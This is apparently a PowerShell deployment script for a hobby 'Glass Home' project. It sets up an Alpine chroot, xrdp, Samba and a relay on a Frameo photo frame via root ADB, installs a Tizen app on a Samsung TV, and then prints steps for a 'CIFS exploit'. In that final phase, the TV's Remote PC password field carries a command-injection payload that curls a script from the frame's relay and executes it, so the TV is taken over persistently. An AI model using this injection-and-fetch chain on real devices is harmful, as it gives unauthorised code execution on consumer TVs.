# Glass Home - Full autonomous deployment script
# Deploys everything from scratch: Frameo Alpine chroot + APK + TV WGT
# Run from: the Glass Home TV project directory
# Usage: .\deploy.ps1
$ErrorActionPreference = 'Continue'
$root = $PSScriptRoot

# ---- Tool paths ----
$adbCandidates = @(
    'C:\platform-tools\adb.exe',
    (Join-Path $env:USERPROFILE 'glass-home-tools\platform-tools\adb.exe'),
    (Join-Path $env:USERPROFILE 'Downloads\platform-tools\adb.exe')
)
$adb = $adbCandidates | Where-Object { Test-Path $_ } | Select-Object -First 1
if (-not $adb) { throw "adb.exe not found. Install Android platform-tools to C:\platform-tools\ or ~/glass-home-tools/platform-tools/" }

# Tizen CLI (for TV WGT install)
. (Join-Path $root 'glass-home\scripts\tizen-env.ps1')

# Frameo address: override with $env:FRAMEO_IP, else the usual LAN default.
$FRAMEO_IP = if ($env:FRAMEO_IP) { $env:FRAMEO_IP } else { '192.168.0.139' }
$FRAMEO = "${FRAMEO_IP}:5555"
if (-not ($env:TV_IP -match '^\d{1,3}(\.\d{1,3}){3}$')) {
    throw "TV_IP not set to a valid IPv4 address by tizen-env.ps1 (got '$($env:TV_IP)')"
}
$TV = "$($env:TV_IP):26101"

function Write-Log($msg) { Write-Host "`n=== $msg ===" -ForegroundColor Cyan }
function Write-Ok($msg)  { Write-Host "  OK: $msg" -ForegroundColor Green }
function Write-Wrn($msg) { Write-Host "  WARN: $msg" -ForegroundColor Yellow }
function Write-Err($msg) { Write-Host "  FAIL: $msg" -ForegroundColor Red }

# ============================================================
# PHASE 1: Frameo - Alpine chroot + xrdp + Samba
# ============================================================
Write-Log "Phase 1: Connecting to Frameo ($FRAMEO)"
& $adb disconnect 2>&1 | Out-Null
$connectOut = & $adb connect $FRAMEO 2>&1
Write-Host "  $connectOut"
Start-Sleep -Seconds 2

# Check connection - look for "connected" in the connect output
$connectStr = "$connectOut"
if ($connectStr -notmatch 'connected') {
    Write-Err "Cannot connect to Frameo at $FRAMEO"
    Write-Host "  Make sure the Frameo is on and ADB debugging is enabled."
    exit 1
}
Write-Ok "Connected to Frameo"

# Check if we have root (Frameo typically runs adbd as root)
$whoami = (& $adb -s $FRAMEO shell whoami 2>&1) -join ''
$isRoot = $whoami.Trim() -eq 'root'
if (-not $isRoot) {
    & $adb -s $FRAMEO root 2>&1 | Out-Null
    Start-Sleep -Seconds 3
    & $adb connect $FRAMEO 2>&1 | Out-Null
    Start-Sleep -Seconds 2
    $whoami = (& $adb -s $FRAMEO shell whoami 2>&1) -join ''
    $isRoot = $whoami.Trim() -eq 'root'
}
if ($isRoot) { Write-Ok "ADB running as root" } else { Write-Wrn "ADB not root, will use su" }

Write-Log "Phase 1a: Pushing files to Frameo"
& $adb -s $FRAMEO push (Join-Path $root 'setup_frameo.sh') '/sdcard/setup_frameo.sh' 2>&1 | ForEach-Object { Write-Host "  $_" }
& $adb -s $FRAMEO push (Join-Path $root 'diag.sh') '/sdcard/diag.sh' 2>&1 | ForEach-Object { Write-Host "  $_" }
Write-Ok "Files pushed"

Write-Log "Phase 1b: Running Alpine chroot setup on Frameo (this takes a few minutes)"
Write-Host "  Installing Alpine Linux + xrdp + Samba..."
# `adb shell` returns adb's own exit code on many versions, not the remote
# script's, so capture the remote exit with a sentinel and parse it.
if ($isRoot) {
    $remoteCmd = "sh /sdcard/setup_frameo.sh; echo __RC=`$?"
} else {
    $remoteCmd = "su -c 'sh /sdcard/setup_frameo.sh; echo __RC=`$?'"
}
$setupOut = & $adb -s $FRAMEO shell $remoteCmd 2>&1
$setupOut | ForEach-Object { Write-Host "  $_" }
$rcLine = ($setupOut | Select-String -Pattern '__RC=(\d+)' | Select-Object -Last 1)
if ($rcLine -and $rcLine.Matches[0].Groups[1].Value -eq '0') {
    Write-Ok "Alpine setup complete"
} elseif ($rcLine) {
    Write-Wrn "setup_frameo.sh returned exit code $($rcLine.Matches[0].Groups[1].Value) - check output above"
} else {
    Write-Wrn "Could not determine setup_frameo.sh exit code (no __RC marker) - check output above"
}

# Verify services are listening
Start-Sleep -Seconds 3
$ports = (& $adb -s $FRAMEO shell "netstat -ltn 2>/dev/null" 2>&1) -join "`n"
$samba445   = $ports -match ':445\s'
$xrdp3389   = $ports -match ':3389\s'
$relay18080 = $ports -match ':18080\s'
$dcerpcdOk  = ((& $adb -s $FRAMEO shell "ps 2>/dev/null" 2>&1) -join "`n") -match 'rpcd_classic'
if ($samba445)   { Write-Ok "Samba listening on :445" }        else { Write-Wrn "Samba NOT on :445 yet" }
if ($dcerpcdOk)  { Write-Ok "Persistent RPC (rpcd_classic) UP" } else { Write-Wrn "rpcd_classic NOT running yet" }
if ($xrdp3389)   { Write-Ok "xrdp listening on :3389" }        else { Write-Wrn "xrdp NOT on :3389 yet" }
if ($relay18080) { Write-Ok "Relay listening on :18080" }      else { Write-Wrn "Relay NOT on :18080 - APK may not be running yet" }

# ============================================================
# PHASE 2: Install GlassHomeSync APK on Frameo
# ============================================================
Write-Log "Phase 2: Installing GlassHomeSync APK on Frameo"
$apk = Join-Path $root 'glass-home\frame-sync\out\GlassHomeSync.apk'
if (-not (Test-Path $apk)) {
    Write-Wrn "GlassHomeSync.apk not found at $apk"
    Write-Host "  Build it first: cd glass-home\frame-sync; .\build.ps1"
} else {
    & $adb -s $FRAMEO install -r $apk 2>&1 | ForEach-Object { Write-Host "  $_" }
    if ($LASTEXITCODE -eq 0) { Write-Ok "APK installed" } else { Write-Wrn "APK install returned $LASTEXITCODE" }

    # Start the sync service
    Write-Host "  Starting GlassHomeSync service..."
    & $adb -s $FRAMEO shell am startservice au.glasshome.framesync/.SyncService 2>&1 | ForEach-Object { Write-Host "  $_" }
    Start-Sleep -Seconds 3

    # Verify relay is now listening
    $ports2 = (& $adb -s $FRAMEO shell "netstat -ltn 2>/dev/null" 2>&1) -join "`n"
    if ($ports2 -match ':18080\s') { Write-Ok "Relay server now listening on :18080" }
    else { Write-Wrn "Relay not on :18080 - open the GlassHomeSync app on the Frameo manually" }
}

# Copy diag.sh to where the relay serves it
$filesDir = '/sdcard/Android/data/au.glasshome.framesync/files'
& $adb -s $FRAMEO shell "mkdir -p $filesDir" 2>&1 | Out-Null
& $adb -s $FRAMEO push (Join-Path $root 'diag.sh') "$filesDir/diag.sh" 2>&1 | ForEach-Object { Write-Host "  $_" }
Write-Ok "diag.sh placed for relay server"

# ============================================================
# PHASE 3: Install Glass Home WGT on the TV
# ============================================================
Write-Log "Phase 3: Installing Glass Home on the TV ($TV)"

# Rebuild WGT if missing or if any file under glass-home\app\ is newer than dist\GlassHome.wgt
$wgt = Join-Path $root 'glass-home\dist\GlassHome.wgt'
$newestApp = Get-ChildItem -LiteralPath (Join-Path $root 'glass-home\app') -Recurse -File |
    Where-Object { $_.FullName -notmatch '\\\.buildResult\\' } |
    Sort-Object LastWriteTime -Descending | Select-Object -First 1
$needsBuild = (-not (Test-Path $wgt)) -or ($newestApp -and $newestApp.LastWriteTime -gt (Get-Item $wgt).LastWriteTime)
if ($needsBuild) {
    Write-Host "  Building GlassHome.wgt..."
    Push-Location (Join-Path $root 'glass-home')
    try { & powershell -File '.\scripts\build.ps1' 2>&1 | ForEach-Object { Write-Host "  $_" } }
    finally { Pop-Location }
}

if (-not (Test-Path $wgt)) {
    Write-Err "GlassHome.wgt not found - build failed or Tizen CLI not set up"
    Write-Host "  You can install manually later: cd glass-home; .\scripts\install.ps1"
} else {
    & sdb connect $TV 2>&1 | ForEach-Object { Write-Host "  $_" }
    Start-Sleep -Seconds 2

    $sdbDevices = (& sdb devices 2>&1) -join "`n"
    # Match the exact SDB target (IP:26101) on an online 'device' line, not a bare
    # IP substring — otherwise a longer IP (.13 vs .139) or an offline/unauthorized
    # entry would falsely pass and we'd try to install against an unusable TV.
    if ($sdbDevices -match ("(?m)^" + [regex]::Escape($TV) + "\s+device\b")) {
        & tizen install-permit -s $TV 2>&1 | ForEach-Object { Write-Host "  $_" }
        & tizen install -s $TV -n GlassHome.wgt -- (Join-Path $root 'glass-home\dist') 2>&1 | ForEach-Object { Write-Host "  $_" }
        if ($LASTEXITCODE -eq 0) {
            Write-Ok "Glass Home WGT installed on TV"
            & tizen run -s $TV -p GlassHome1.GlassHome 2>&1 | ForEach-Object { Write-Host "  $_" }
            Write-Ok "Glass Home launched"
        } else {
            Write-Wrn "WGT install returned $LASTEXITCODE"
        }
    } else {
        Write-Wrn "Cannot connect to TV via SDB"
        Write-Host "  Make sure Developer Mode is on and developerIP is set to this PC's IP"
        Write-Host "  You can install manually later: cd glass-home; .\scripts\install.ps1"
    }
}

# ============================================================
# PHASE 4: Instructions for CIFS exploit (requires TV remote)
# ============================================================
Write-Log 'Phase 4: CIFS Exploit (manual step - needs TV remote)'
Write-Host ''
Write-Host '  The Frameo is ready. Now trigger the exploit on the TV:' -ForegroundColor White
Write-Host ''
Write-Host '  1. On the TV: press Source button on the remote' -ForegroundColor White
Write-Host '  2. Select Remote PC (or Remote Access)' -ForegroundColor White
Write-Host '  3. Add a new PC connection:' -ForegroundColor White
Write-Host '       Address:  192.168.0.139' -ForegroundColor Yellow
Write-Host '       Username: tv' -ForegroundColor Yellow
Write-Host '       Password: $(/usr/bin/curl${IFS}http://192.168.0.139:18080/d${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)' -ForegroundColor Yellow
Write-Host '  4. Connect - you should see an xrdp login screen' -ForegroundColor White
Write-Host '  5. Click Shared Folder in the toolbar at the top' -ForegroundColor White
Write-Host '     You may need a physical mouse - the Samsung remote' -ForegroundColor White
Write-Host '     alone may not reach the toolbar' -ForegroundColor White
Write-Host '  6. Wait about 10 seconds - the exploit fires silently' -ForegroundColor White
Write-Host ''
Write-Host '  After the exploit fires, Glass Home becomes the home screen,' -ForegroundColor Green
Write-Host '  the Home button is intercepted, bloatware is disabled,' -ForegroundColor Green
Write-Host '  and everything persists across reboots.' -ForegroundColor Green
Write-Host ''

# ============================================================
# Summary
# ============================================================
Write-Log 'Deployment Summary'
$summary = @()
if ($samba445)  { $summary += 'Samba (445): UP' } else { $summary += 'Samba (445): check manually' }
if ($xrdp3389)  { $summary += 'xrdp (3389): UP' } else { $summary += 'xrdp (3389): check manually' }
if ($relay18080 -or ($ports2 -and $ports2 -match ':18080\s')) { $summary += 'Relay (18080): UP' } else { $summary += 'Relay (18080): start GlassHomeSync on Frameo' }
$summary += 'diag.sh: deployed to Frameo'
if (Test-Path $wgt) { $summary += 'GlassHome.wgt: built' } else { $summary += 'GlassHome.wgt: needs build' }
$summary | ForEach-Object { Write-Host "  $_" }
Write-Host ''
Write-Host '  Next: Do Phase 4 (CIFS exploit) on the TV with the remote.' -ForegroundColor Cyan
